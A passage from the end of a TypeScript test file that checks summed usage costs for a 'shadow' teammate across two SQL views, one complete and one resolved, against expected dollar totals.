    const [base] = await t.client<{ usd: string }[]>`
      SELECT COALESCE(SUM(cost_usd), 0)::text AS usd FROM v_complete_usage
       WHERE teammate_id = ${shadow}::uuid`
    expect(Number(base!.usd)).toBeCloseTo(SHADOW_USD + SHADOW_KEPT_USD, 6)
    const [resolved] = await t.client<{ usd: string }[]>`
      SELECT COALESCE(SUM(cost_usd), 0)::text AS usd FROM v_resolved_usage
       WHERE teammate_id = ${shadow}::uuid`
    expect(Number(resolved!.usd)).toBeCloseTo(SHADOW_KEPT_USD, 6)
  })
})
